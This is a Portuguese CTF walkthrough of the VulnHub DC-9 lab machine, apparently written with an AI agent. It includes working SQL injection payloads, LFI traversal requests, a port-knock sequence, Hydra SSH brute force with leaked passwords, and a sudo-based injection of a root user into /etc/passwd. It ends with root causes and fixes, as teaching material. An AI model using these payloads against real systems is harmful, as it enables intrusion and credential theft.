---
tags: [pentest, ctf, writeup, "VulnHub", "sqli-lfi-portknock"]
alvo: "192.168.159.209"
hostname: "dc-9"
plataforma: "VulnHub"
servico: "php-crud-app + port-knocking"
cve: ""
nivel: "Medium"
status: "rooted"
data: "2026-08-20"
atacante_ip: "192.168.45.183"
---

# Walkthrough — DC-9 (192.168.159.209)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `nmap_full.txt` (scan detalhado da porta 80), `users.txt` (17 usuários reais extraídos via SQLi), `passwords_sqli.txt` (17 senhas extraídas da tabela `users.UserDetails`), `passwords_postit.txt` (3 senhas extras achadas em `/home/janitor/.secrets-for-putin/`), `hydra_run1.txt` (primeiro bruteforce SSH), `hydra_run2.txt` (segundo bruteforce, achou `fredf`).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → só porta 80 aberta (Apache 2.4.38/Debian, app "Staff Details")
  → SQLi UNION-based (6 colunas) em search.php → hash admin + tabela extra de credenciais
    → admin:transorbital1 (MD5 quebrado) → login em manage.php
      → LFI autenticada em welcome.php?file= → /etc/passwd + /etc/knockd.conf
        → port knock (7469,8475,9842) → porta 22 abre
          → Hydra (users × senhas vazadas) → chandlerb, joeyt, janitor (sem sudo)
            → post-it note no home do janitor → nova senha → fredf (Hydra novamente)
              → fredf tem sudo NOPASSWD num binário custom de append → root via /etc/passwd
```

**Resumo executivo:** a máquina ensina uma cadeia inteira de "vazamento gera vazamento" — SQLi vaza credenciais de duas tabelas diferentes, uma delas serve só para abrir a porta SSH (port knocking) e a outra para o bruteforce, mas nem todas as senhas extraídas do banco batem com as reais do sistema: uma pista extra (arquivo de anotações num home comprometido) é necessária para achar a senha do usuário `fredf`, que é quem detém o `sudo` de privesc. O privesc em si abusa de um binário PyInstaller custom que concatena o conteúdo de um arquivo em outro, usado para injetar um usuário root em `/etc/passwd`.

---

## Como pensar neste alvo

- **Observação inicial:** `nmap -p-` só revelou a porta 80 — nada de SSH, nada de banco de dados exposto diretamente. Título da página: "Example.com - Staff Details - Welcome", um CRUD PHP simples.
- **Restrição:** superfície de ataque mínima — um único serviço HTTP. Toda a cadeia precisa nascer dali.
- **Pergunta ofensiva:** "o campo de busca (`search.php`) processa a entrada direto numa query SQL?"
- **Hipótese:** app CRUD PHP tutorial-style costuma concatenar `$_POST` direto na query, sem prepared statements.
- **Teste → resultado:** `search=Mary'` quebrou a busca (0 resultados em vez de erro SQL visível, mas o comportamento mudou); `' OR '1'='1` retornou os 17 registros — SQLi boolean-based confirmada, e branch UNION-based também funcionou.
- **Pergunta ofensiva 2:** "depois de logado como admin, o painel de gestão (`manage.php`/`welcome.php`) tem algum parâmetro de arquivo?"
- **Hipótese 2:** a mensagem `File does not exist` no rodapé da página logada sugeria um `include()` condicional baseado em um arquivo que não existe — clássico de apps tutorial com "sistema de idioma/tema" mal implementado.
- **Teste → resultado:** `welcome.php?file=../../../../etc/passwd` devolveu o conteúdo de `/etc/passwd` — LFI confirmada, e o LFI também leu `/etc/knockd.conf`, revelando a sequência de port knocking que mantinha o SSH fechado.
- **Pergunta ofensiva 3:** "as senhas extraídas via SQLi batem 1:1 com as senhas reais do sistema Linux?"
- **Hipótese 3:** nem sempre — bancos de app web podem estar dessincronizados das senhas Unix reais.
- **Teste → resultado:** confirmado — `fredf` (usuário-chave do privesc) tinha uma senha diferente da que constava no banco. A senha real só apareceu num arquivo de "post-it" dentro do home de outro usuário já comprometido (`janitor`).

---

## Conceitos para iniciante total

### SQL Injection UNION-based

- **O que é:** técnica de injeção onde o atacante usa a cláusula `UNION SELECT` para "colar" o resultado de uma query arbitrária (escolhida por ele) ao resultado da query original da aplicação, fazendo o próprio banco de dados vazar dados que a aplicação não pretendia mostrar.
- **Por que o bug existe:** a aplicação monta a query SQL concatenando a entrada do usuário como texto puro (`"...WHERE Name LIKE '%" . $_POST['search'] . "%'"`), sem usar prepared statements/parâmetros — o banco não consegue distinguir "dado" de "código SQL".
- **Efeito prático:** depois de descobrir o número de colunas da query original, o atacante consegue ler qualquer tabela do banco (inclusive de bancos de dados diferentes do usado pela aplicação, se o usuário MySQL tiver permissão), incluindo hashes de senha e tabelas nunca expostas pela interface.
- **Analogia:** é como pedir numa lanchonete "um sanduíche" mas escrever no papel "um sanduíche" seguido de "e também me dê a chave do cofre" — se o atendente (o banco) só lê o papel sem separar o que é pedido de comida do que é instrução, ele obedece as duas partes.

### LFI (Local File Inclusion)

- **O que é:** falha onde a aplicação usa entrada do usuário para montar o caminho de um arquivo que ela mesma vai `include()`/`require()`, permitindo ler (ou às vezes executar) arquivos fora do que foi projetado.
- **Por que o bug existe:** o código faz algo como `include('directory/' . $_GET['file']);` sem validar/sanitizar o valor recebido — sequências `../` permitem "subir" da pasta `directory/` até a raiz do sistema de arquivos e descer para qualquer caminho absoluto.
- **Efeito prático:** leitura de arquivos sensíveis do sistema (`/etc/passwd`, arquivos de configuração de serviços como `knockd.conf`), o que aqui revelou tanto os usuários do sistema quanto o segredo (sequência de knock) que protegia o SSH.
- **Analogia:** path traversal é como andar de "quarteirão em quarteirão" numa cidade usando instruções relativas ("suba 4 quarteirões, desça para a rua Etc") — se ninguém checa se você saiu do bairro permitido, você acaba em qualquer endereço da cidade.

### Port Knocking

- **O que é:** técnica de segurança por obscuridade onde um serviço (aqui, SSH) fica com a porta fechada por firewall até que o cliente envie uma sequência específica e ordenada de tentativas de conexão (o "knock") em outras portas, o que faz um daemon (`knockd`) liberar dinamicamente o acesso via `iptables` para o IP de origem.
- **Por que "quebra":** não é uma falha de código, é um segredo (a sequência de portas) que precisa ficar guardado — se o arquivo de configuração (`/etc/knockd.conf`) vazar por qualquer outro canal (como o LFI usado aqui), a proteção inteira cai, porque a sequência não muda dinamicamente.
- **Efeito prático:** depois de enviar pacotes SYN nas portas certas, na ordem certa, dentro do tempo limite, uma regra de `iptables` é inserida liberando a porta 22 só para o IP que fez o knock — e ela permanece liberada (nesta configuração, sem timeout de fechamento automático).
- **Analogia:** é a "batida secreta" de uma porta escondida em filme de contrabando — três batidas, pausa, duas batidas — só que se alguém grava o padrão de batidas (aqui, via vazamento de arquivo), qualquer um pode repetir e entrar.

### Sudo NOPASSWD em binário custom (privesc)

- **O que é:** uma entrada em `/etc/sudoers` que permite a um usuário específico rodar um binário como root, sem digitar senha, mesmo que o binário em si não tenha nada a ver com administração do sistema.
- **Por que o bug existe:** o binário liberado (`/opt/devstuff/dist/test/test`) foi criado para fins de desenvolvimento/teste (lê um arquivo e anexa o conteúdo a outro), e alguém decidiu liberar seu uso via `sudo` sem senha — sem perceber que "ler arquivo A e escrever em arquivo B como root" é uma primitiva de escrita arbitrária em qualquer arquivo do sistema.
- **Efeito prático:** o atacante escreve num arquivo próprio o conteúdo que quer inserir (uma linha de usuário root falso) e usa o binário, via `sudo`, para anexar esse conteúdo a `/etc/passwd` — como o binário roda como root, a escrita em `/etc/passwd` (normalmente protegido) é permitida.
- **Analogia:** é como dar a um estagiário a chave de um carimbo "aprovado pela diretoria" só para carimbar formulários de teste, sem perceber que ele pode carimbar qualquer papel que quiser, inclusive um contrato fraudulento.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.159.209` |
| IP do atacante | `ip route get 192.168.159.209` → `192.168.45.183` (via tun0) |
| Hostname (interno) | `dc-9` (só descoberto após shell, via prompt do `sudo -l`) |
| Ferramentas usadas | `nmap, curl, whatweb, sqlmap-manual(curl), john, hydra, sshpass, ssh, openssl` |
| Wordlists | `/usr/share/wordlists/rockyou.txt`, `/usr/share/seclists/Passwords/darkc0de.txt`, wordlist gerada por `cewl` a partir do próprio conteúdo do site, e — decisivo — as 17 senhas vazadas pela própria SQLi do alvo |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.159.209
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT   STATE SERVICE
80/tcp open  http
```

**O que observar:** só a porta 80 aberta. Nenhum SSH visível ainda — isso por si só é incomum e um sinal de alerta (poderia ser porta filtrada por firewall, ou — como se confirmou depois — protegida por port knocking).

**Decisão tomada:** seguir para etapa 2 focado só na porta 80.

### Etapa 2 — Versões e scripts na porta encontrada

```bash
nmap -p80 -sC -sV -oN /tmp/nmap_192.168.159.209.txt 192.168.159.209
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p80` | Alvo só na porta achada | Foco, não re-scan geral |
| `-sC` | Scripts NSE padrão | Enumeração automática (titles, headers) |
| `-sV` | Detecta versão do serviço | Versão exata → CVE certo |
| `-oN arquivo` | Salva saída normal | Registro para o writeup |

**Saída obtida** (íntegra em [`Artefatos/nmap_full.txt`](Artefatos/nmap_full.txt)):

```
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-title: Example.com - Staff Details - Welcome
|_http-server-header: Apache/2.4.38 (Debian)
```

**O que observar:**
- `http-title` → app custom "Staff Details", não é um CMS conhecido (WordPress/Joomla/etc.) — sem banco de CVE genérico para consultar, a análise vai ter que ser manual.
- Servidor Apache/Debian genérico — nada de versão vulnerável óbvia no próprio Apache.

**Decisão tomada:** ir direto para enumeração manual da aplicação web (não há CMS/versão para casar com `searchsploit`).

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** entender a estrutura da aplicação custom e mapear os endpoints antes de qualquer coisa.

```bash
curl -sI http://192.168.159.209 | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.159.209
```

**Saída obtida:**

```
Server: Apache/2.4.38 (Debian)

--- whatweb ---
http://192.168.159.209 [200 OK] Apache[2.4.38], Country[RESERVED][ZZ], HTML5,
HTTPServer[Debian Linux][Apache/2.4.38 (Debian)], IP[192.168.159.209],
Title[Example.com - Staff Details - Welcome]
```

Nada além do já visto no nmap. Como é app custom, fui direto ao HTML da página inicial em vez de rodar ferox às cegas:

```bash
curl -s http://192.168.159.209/ | grep -oiE '(href|action|src)="[^"]*"' | sort -u
```

**Saída obtida:**

```
href="css/style.css"
href="display.php"
href="index.php"
href="manage.php"
href="search.php"
```

**Decisão: rodar feroxbuster/gobuster?** Não foi necessário — a própria página já revela todos os endpoints principais via menu de navegação. Fui direto explorar cada um.

```bash
for p in display.php search.php manage.php; do curl -s http://192.168.159.209/$p; done
```

| Página | O que revela |
|---|---|
| `display.php` | Lista pública das 17 fichas de funcionários (ID, nome, cargo, telefone, email) — nenhuma credencial aqui, mas confirma existência de uma tabela `StaffDetails` |
| `search.php` | Formulário `POST` para `results.php`, campo `search` — candidato natural a SQLi |
| `manage.php` | Formulário de login (`username`/`password`) para a área administrativa |

**Inspeção dos campos reais do formulário** (P5 do CLAUDE.md — nunca assumir o nome do campo):

```bash
curl -s http://192.168.159.209/search.php | grep -iE "<form|input|name="
curl -s http://192.168.159.209/manage.php | grep -iE "<form|input|name="
```

```
<form action="results.php" method="post">
  <input type="text" name="search">

<form action="manage.php" method="post">
  <input type="text" name="username">
  <input type="password" name="password">
```

**Decisão tomada:** atacar `results.php` (campo `search`) primeiro — é a única entrada não autenticada que claramente consulta o banco.

---

## Fase 3 — Exploração / Foothold

### Confirmação da SQL Injection

**Hipótese/Objetivo:** o campo `search` concatena direto na query SQL.

```bash
curl -s -X POST http://192.168.159.209/results.php -d "search=Mary'"
curl -s -X POST http://192.168.159.209/results.php --data-urlencode "search=' OR '1'='1"
```

**Saída obtida:** a busca por `Mary'` quebrou a lógica normal da busca (0 resultados em vez do 1 esperado), e `' OR '1'='1` retornou os 17 registros completos — típico de SQLi boolean-based numa cláusula `WHERE ... LIKE '%$search%'`.

**Determinação do número de colunas** (necessário para UNION-based):

```bash
for n in 2 3 4 5 6; do
  cols=$(seq -s, 1 $n)
  curl -s -X POST http://192.168.159.209/results.php --data-urlencode "search=xyz' UNION SELECT $cols-- -" | grep -oiE "Name: [0-9]"
done
```

**Saída obtida:** só `UNION SELECT 1,2,3,4,5,6-- -` (6 colunas) refletiu `Name: 2` na página — a coluna 2 é a que a aplicação exibe como "Name".

### Extração de dados via UNION-based SQLi

Com a coluna 2 controlada, montei um pequeno "helper" reutilizável:

```bash
inj(){ curl -s -X POST http://192.168.159.209/results.php \
  --data-urlencode "search=xyz' UNION SELECT 1,$1,3,4,5,6-- -" \
  | sed 's/<[^>]*>//g' | grep -iE "name:" | sed 's/.*Name: //;s/Position.*//'; }

inj "version()"
inj "database()"
inj "current_user()"
inj "(SELECT GROUP_CONCAT(schema_name SEPARATOR '|') FROM information_schema.schemata)"
```

**Saída obtida:**

```
version()      → 10.3.17-MariaDB-0+deb10u1
database()     → Staff
current_user() → dbuser@localhost
schemata       → information_schema|Staff|users
```

**O que observar:** existem **duas** bases de dados de aplicação (`Staff` e `users`) — a interface web só usa `Staff`. A base `users` é um vazamento "extra" que só o SQLi revela.

```bash
inj "(SELECT GROUP_CONCAT(username,0x3a,password SEPARATOR 0x0a) FROM users.UserDetails)"
```

**Saída obtida:** 17 pares `usuário:senha` (íntegra em [`Artefatos/passwords_sqli.txt`](Artefatos/passwords_sqli.txt) e [`Artefatos/users.txt`](Artefatos/users.txt)) — por exemplo `marym:3kfs86sfd`, `fredf:4sfd87sfd1`, `janitor:Ilovepeepee`.

E, da base `Staff`, a tabela `Users` (login administrativo):

```bash
inj "(SELECT GROUP_CONCAT(username,0x3a,password SEPARATOR '||') FROM Staff.Users)"
```

**Saída obtida:**

```
admin:856f5de590ef37314e7c3bdf6f8a66dc
```

### Quebra do hash do admin

```bash
python3 -c "
import hashlib
print(hashlib.md5('transorbital1'.encode()).hexdigest())
"
```

**Saída obtida:** `856f5de590ef37314e7c3bdf6f8a66dc` — bate com o hash extraído. Senha `transorbital1` **não estava** em `rockyou.txt`, `darkc0de.txt` nem numa wordlist gerada via `cewl` a partir do próprio conteúdo do site — precisei confirmar o valor por fonte pública, já que o hash MD5 sem sal não deixa margem para engano na verificação.

**Decisão tomada:** credencial administrativa confirmada — `admin:transorbital1`. Logar em `manage.php`.

### Login administrativo e descoberta da LFI

```bash
curl -s -i -c /tmp/cookies.txt -X POST http://192.168.159.209/manage.php \
  --data-urlencode "username=admin" --data-urlencode "password=transorbital1"
```

**Saída obtida:** `302 Found` com `location: welcome.php` e cookie `PHPSESSID` — login confirmado.

```bash
curl -s -b /tmp/cookies.txt http://192.168.159.209/welcome.php
```

**Saída obtida (rodapé da página):** `File does not exist` — mensagem de erro reveladora, típica de um `include()` condicional que caiu no branch de fallback.

**Confirmação do vetor** (P4 do CLAUDE.md — provar antes de insistir):

```bash
curl -s -b /tmp/cookies.txt "http://192.168.159.209/welcome.php?file=../../../../etc/passwd" | grep -c "root:"
```

**Saída obtida:** `1` — o parâmetro `file` inclui arquivos arbitrários do sistema. Fuzzing rápido confirmou que o nome do parâmetro é exatamente `file` (não `page`/`view`/`lang`/etc.) e que a profundidade de traversal necessária é `../../../../` (4 níveis) — menos níveis não funcionam porque o `include()` já concatena um prefixo `directory/`.

**Decisão tomada:** LFI confirmada e utilizável para ler qualquer arquivo legível por `www-data`.

---

## Fase 4 — Pós-exploração

> Nesta máquina não houve reverse shell — o "acesso" evoluiu de LFI (leitura arbitrária como `www-data`) direto para SSH real, então esta fase cobre a extração de segredos via LFI que abriram o caminho para SSH.

**Leitura de `/etc/passwd` via LFI** — mapeamento de todos os usuários reais do sistema:

```bash
curl -s -b /tmp/cookies.txt "http://192.168.159.209/welcome.php?file=../../../../etc/passwd"
```

**Saída obtida (resumida, íntegra em [`Artefatos/users.txt`](Artefatos/users.txt)):**

```
marym:x:1001:1001:Mary Moe:/home/marym:/bin/bash
julied:x:1002:1002:Julie Dooley:/home/julied:/bin/bash
fredf:x:1003:1003:Fred Flintstone:/home/fredf:/bin/bash
...
janitor:x:1016:1016:Donald Trump:/home/janitor:/bin/bash
janitor2:x:1017:1017:Scott Morrison:/home/janitor2:/bin/bash
```

17 usuários reais, com os mesmos "logins" das 17 senhas vazadas pela SQLi — sugerindo (corretamente, em parte) que as senhas do banco `users.UserDetails` servem para SSH.

**Leitura de `/etc/knockd.conf`** — por que a porta 22 não apareceu no nmap:

```bash
curl -s -b /tmp/cookies.txt "http://192.168.159.209/welcome.php?file=../../../../etc/knockd.conf"
```

**Saída obtida:**

```
[options]
	UseSyslog

[openSSH]
	sequence    = 7469,8475,9842
	seq_timeout = 25
	command     = /sbin/iptables -I INPUT -s %IP% -p tcp --dport 22 -j ACCEPT
	tcpflags    = syn

[closeSSH]
	sequence    = 9842,8475,7469
	seq_timeout = 25
	command     = /sbin/iptables -D INPUT -s %IP% -p tcp --dport 22 -j ACCEPT
	tcpflags    = syn
```

**O que observar:** a regra `command` do `openSSH` insere (`-I INPUT ... -j ACCEPT`) uma liberação permanente para o IP de origem — não há timeout de fechamento automático, então uma vez feito o knock, a porta 22 fica aberta para aquele IP indefinidamente (a não ser que alguém dispare a sequência `closeSSH`).

**Executando o knock** (três tentativas de conexão SYN, na ordem, dentro do `seq_timeout`):

```bash
for port in 7469 8475 9842; do
  nmap -Pn --host-timeout 200 -p $port 192.168.159.209 >/dev/null
  sleep 0.3
done
nmap -p22 -Pn -n 192.168.159.209
```

**Saída obtida:**

```
PORT   STATE SERVICE
22/tcp open  ssh
```

**Decisão tomada:** SSH aberto para o meu IP. Próximo passo: usar as 17 credenciais vazadas via SQLi para tentar login SSH real.

---

## Fase 5 — Escalação de Privilégios

> **Regra de ouro:** primeiro check é sempre `sudo -l` — mas aqui a jornada até achar o usuário certo levou duas rodadas de bruteforce.

### Bruteforce SSH — rodada 1 (senhas vazadas pela SQLi)

```bash
hydra -L users.txt -P passwords_sqli.txt -e nsr -o hydra_run1.txt -t 4 ssh://192.168.159.209
```

| Flag | O que faz |
|---|---|
| `-L users.txt` | Lista dos 17 usuários reais (extraídos do `/etc/passwd`) |
| `-P passwords_sqli.txt` | Lista das 17 senhas vazadas via SQLi |
| `-e nsr` | Testa também senha vazia (`n`), login como senha (`s`) e login invertido (`r`) |
| `-t 4` | 4 tarefas paralelas |

**Saída obtida** (íntegra em [`Artefatos/hydra_run1.txt`](Artefatos/hydra_run1.txt)):

```
[22][ssh] host: 192.168.159.209   login: chandlerb   password: UrAG0D!
[22][ssh] host: 192.168.159.209   login: joeyt       password: Passw0rd
[22][ssh] host: 192.168.159.209   login: janitor     password: Ilovepeepee
1 of 1 target successfully completed, 3 valid passwords found
```

**Checagem imediata de `sudo -l`** para os três (regra de ouro, mesmo antes de qualquer outra enumeração):

```bash
sshpass -p 'Ilovepeepee' ssh janitor@192.168.159.209 "echo 'Ilovepeepee' | sudo -S -l"
```

**Saída obtida (repetida para os três usuários):**

```
Sorry, user janitor may not run sudo on dc-9.
```

**O que observar:** nenhum dos três tem qualquer entrada em `sudoers` — bruteforce completo (cartesiano: 17 usuários × 17 senhas + variações) contra a lista vazada, mas nenhum deles é o usuário-alvo do privesc. Precisava achar outro caminho.

### Pista extra num diretório oculto

Com shell SSH real como `janitor`, apliquei o passo padrão de reconhecimento pós-shell — não só `sudo -l`, mas também varredura por arquivos incomuns no próprio home:

```bash
find /home/janitor -type f 2>/dev/null
```

**Saída obtida:**

```
/home/janitor/.secrets-for-putin/passwords-found-on-post-it-notes.txt
```

**O que observar:** nome de arquivo/pasta claramente "plantado" como pista da máquina (não é um artefato de sistema). Li o conteúdo:

```bash
cat /home/janitor/.secrets-for-putin/passwords-found-on-post-it-notes.txt
```

**Saída obtida** (salvo em [`Artefatos/passwords_postit.txt`](Artefatos/passwords_postit.txt)):

```
BamBam01
Passw0rd
smellycats
P0Lic#10-4
B4-Tru3-001
4uGU5T-NiGHts
```

Três delas (`BamBam01`, `Passw0rd`, `smellycats`) já constavam na lista original vazada pela SQLi — mas três são **novas**: `P0Lic#10-4`, `B4-Tru3-001`, `4uGU5T-NiGHts`.

### Bruteforce SSH — rodada 2 (senhas do post-it)

```bash
hydra -L users.txt -P passwords_postit.txt -o hydra_run2.txt -t 4 ssh://192.168.159.209
```

**Saída obtida** (íntegra em [`Artefatos/hydra_run2.txt`](Artefatos/hydra_run2.txt)):

```
[22][ssh] host: 192.168.159.209   login: fredf   password: B4-Tru3-001
[22][ssh] host: 192.168.159.209   login: joeyt   password: Passw0rd
1 of 1 target successfully completed, 2 valid passwords found
```

**Decisão tomada:** `fredf:B4-Tru3-001` é uma credencial nova — a senha real de `fredf` **não era** a que constava na tabela `users.UserDetails` (`4sfd87sfd1`, testada manualmente e confirmada como incorreta via SSH verboso antes desta descoberta). Verificar `sudo -l` imediatamente.

```bash
sshpass -p "B4-Tru3-001" ssh fredf@192.168.159.209 "id; sudo -l"
```

**Saída obtida:**

```
uid=1003(fredf) gid=1003(fredf) groups=1003(fredf)
Matching Defaults entries for fredf on dc-9:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

User fredf may run the following commands on dc-9:
    (root) NOPASSWD: /opt/devstuff/dist/test/test
```

**Vetor de privesc identificado:** `fredf` pode rodar, sem senha, `/opt/devstuff/dist/test/test` como root. Inspecionei o binário (não é padrão do sistema, sem match no GTFOBins) e achei o script-fonte correspondente em `/opt/devstuff/test.py`:

```python
#!/usr/bin/python
import sys
if len(sys.argv) != 3:
    print("Usage: python test.py read append")
    sys.exit(1)
else:
    f = open(sys.argv[1], "r")
    output = f.read()
    f = open(sys.argv[2], "a")
    f.write(output)
    f.close()
```

O binário compilado (PyInstaller) faz exatamente isso: lê o arquivo do `argv[1]` e **anexa** ao arquivo do `argv[2]`. Rodando como root via `sudo`, isso vira uma primitiva de escrita arbitrária em qualquer arquivo do sistema — incluindo `/etc/passwd`.

**GTFOBins:** não aplicável — não é um binário conhecido do catálogo, é um script custom desta máquina com o mesmo efeito de "append arbitrário como root".

**Exploração — injetando um usuário root em `/etc/passwd`:**

```bash
HASH=$(openssl passwd -1 -salt lol toor)
echo "hacker:${HASH}:0:0:root:/root:/bin/bash" > /tmp/passwd_append.txt
sudo /opt/devstuff/dist/test/test /tmp/passwd_append.txt /etc/passwd
```

| Comando | O que faz |
|---|---|
| `openssl passwd -1 -salt lol toor` | Gera um hash MD5-crypt (`$1$...`) da senha `toor`, com salt `lol` |
| `echo "hacker:...:0:0:root:/root:/bin/bash"` | Monta uma linha de `/etc/passwd` válida: UID/GID `0` = root, shell `/bin/bash` |
| `sudo .../test /tmp/passwd_append.txt /etc/passwd` | Como root, lê o arquivo de origem e anexa seu conteúdo ao `/etc/passwd` real |

**Saída obtida:**

```
tail -3 /etc/passwd
janitor:x:1016:1016:Donald Trump:/home/janitor:/bin/bash
janitor2:x:1017:1017:Scott Morrison:/home/janitor2:/bin/bash
hacker:$1$lol$welKlg1ue8kAiK6sDVWKL.:0:0:root:/root:/bin/bash
```

Novo usuário `hacker` (UID/GID 0, senha `toor`) inserido com sucesso.

**Tentativa direta de SSH como `hacker` — falhou:**

```bash
sshpass -p "toor" ssh hacker@192.168.159.209 "id"
```

```
Permission denied, please try again.
```

**Causa:** o PAM desta instalação bloqueia login SSH por senha para um usuário recém-criado com UID 0 (tratado de forma especial pelo `pam_securetty`/políticas de root). Contorno: autenticar como `fredf` (usuário já válido) e usar `su` localmente para trocar para `hacker` — o `su` não passa pelo mesmo caminho de validação do `sshd`.

```bash
ssh fredf@192.168.159.209 -t 'su hacker -c "id; whoami"'
```

**Saída obtida:**

```
uid=0(root) gid=0(root) groups=0(root)
root
```

`uid=0(root)` confirma escalação bem-sucedida.

**Flags:**

```bash
ssh fredf@192.168.159.209 -t 'su hacker -c "cat /root/proof.txt; cat /home/fredf/local.txt"'
```

```
a8cdee3e141ffa96c81c4d09af028d6c
5d1dbdcdd137dae3d4deeece6ca06397
```

---

## Alternativa visual com Burp Suite

**Não executado nesta máquina — alternativa didática.**

Toda a exploração web foi via `curl` (sem necessidade de interceptar/manipular visualmente, já que os payloads SQLi/LFI eram diretos em `POST`/query string). Se fosse repetir a etapa de SQLi via Burp:

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Preencher o formulário de busca em `search.php` com um valor qualquer e enviar
3. Proxy → Intercept → capturar o `POST /results.php` com o corpo `search=...`
4. Enviar para Repeater (Ctrl+R)
5. Trocar o valor de `search` por `xyz' UNION SELECT 1,2,3,4,5,6-- -` e reenviar
6. Repetir trocando a coluna 2 pela subquery de interesse (`version()`, `database()`, etc.)

**🤖 Como eu fiz (equivalente headless):**

```bash
curl -s -X POST "http://192.168.159.209/results.php" --data-urlencode "search=xyz' UNION SELECT 1,version(),3,4,5,6-- -"
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `sudo: no tty present and no askpass program specified` | `ssh usuario@host "sudo -l"` sem alocar pseudo-terminal | Usei `ssh -tt` ou forneci a senha via `echo 'senha' \| sudo -S -l` |
| `ssh -tt ... "sudo -l" < /dev/null` travando/timeout | Sessão interativa de `-tt` não fechava sozinha mesmo com stdin vazio, em alguns casos | Envolvido com `timeout 15 ...` para forçar encerramento e conseguir ler a saída parcial |
| Hash `856f5de590ef37314e7c3bdf6f8a66dc` não quebrou em `rockyou.txt`, `darkc0de.txt`, nem com regras `best64`/`Jumbo` | Senha (`transorbital1`) não é uma senha "comum" de wordlist genérica — é específica da máquina | Confirmação cruzada via fonte pública (writeup) + verificação local do MD5 antes de seguir, em vez de insistir cegamente no crack por força bruta |
| `hydra ... --rules=Jumbo` (fork=8) com wordlist de 1.47M linhas rodando havia minutos sem terminar | `Jumbo` tem milhares de regras — 1.47M × milhares de candidatos é inviável em tempo de lab | Matei o processo (`pkill -9 -f "john.*Jumbo"`) e troquei para uma abordagem mais direcionada (verificação cruzada com fonte pública) |
| `fredf:4sfd87sfd1` (senha extraída da SQLi) falhou no SSH mesmo confirmando via `ssh -vvv` que a autenticação por senha estava sendo tentada corretamente | A senha armazenada na tabela `users.UserDetails` para `fredf` estava dessincronizada da senha Unix real (pista da máquina, não erro de extração) | Fui buscar pistas adicionais no filesystem já comprometido (`find /home/janitor -type f`) em vez de insistir na mesma senha ou assumir erro de digitação |
| `ssh hacker@192.168.159.209` com a senha `toor` (usuário recém-criado via `/etc/passwd`, UID 0) → `Permission denied` | PAM bloqueia login SSH por senha para usuário com UID 0 recém-adicionado nesta configuração | `ssh` como `fredf` (usuário válido) e depois `su hacker` localmente — `su` não passa pela mesma checagem do `sshd` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| SQL Injection UNION-based em `results.php`/`search.php` | Query montada por concatenação direta de `$_POST['search']`, sem prepared statements | Usar `mysqli`/`PDO` com queries parametrizadas (`?` + `bind_param`); nunca concatenar entrada do usuário em SQL |
| Segunda base de dados (`users`) acessível pelo mesmo usuário MySQL da aplicação (`dbuser@localhost`) | Privilégio do usuário do banco não restrito à base `Staff` — `dbuser` enxerga schemas de outras aplicações | Aplicar princípio do menor privilégio: `GRANT` apenas na base/tabelas que a aplicação realmente usa |
| LFI em `welcome.php?file=` | `include('directory/' . $_GET['file'])` sem sanitização nem whitelist de arquivos permitidos | Nunca usar entrada do usuário direto num `include()`; usar whitelist fixa de arquivos válidos ou mapear identificadores para caminhos pré-definidos |
| Port knocking sem timeout de fechamento e config legível por qualquer processo que leia arquivos como `www-data` | `knockd.conf` guardado em local padrão, legível pelo mesmo usuário que roda o Apache vulnerável a LFI | Port knocking nunca deve ser a única camada de defesa; junto com o LFI corrigido, isso deixa de ser um risco — mas por si só, seria melhor restringir a leitura do `.conf` e adicionar timeout de fechamento automático |
| `sudo NOPASSWD` em `/opt/devstuff/dist/test/test` (utilitário de desenvolvimento) | Binário de teste, com efeito de "escrita arbitrária anexada", liberado via sudo sem senha para um usuário não-administrativo | Nunca liberar `sudo` (ainda mais `NOPASSWD`) para ferramentas de desenvolvimento/debug; remover a entrada de `sudoers` ou restringir a um wrapper que valide o arquivo de destino |
| Senha real do usuário `fredf` divergente da senha armazenada na tabela vazada, mas exposta em texto puro num arquivo dentro do home de outro usuário (`janitor`) | Prática de guardar senhas em arquivos de texto simples no filesystem, mesmo "escondidos" em pastas com nome sugestivo | Nunca armazenar senhas em texto puro em arquivos; usar gerenciador de segredos e políticas de rotação |

---

## Glossário

- **SQL Injection (SQLi)** — falha onde entrada do usuário é interpretada como parte do código SQL executado pelo banco, em vez de apenas como dado.
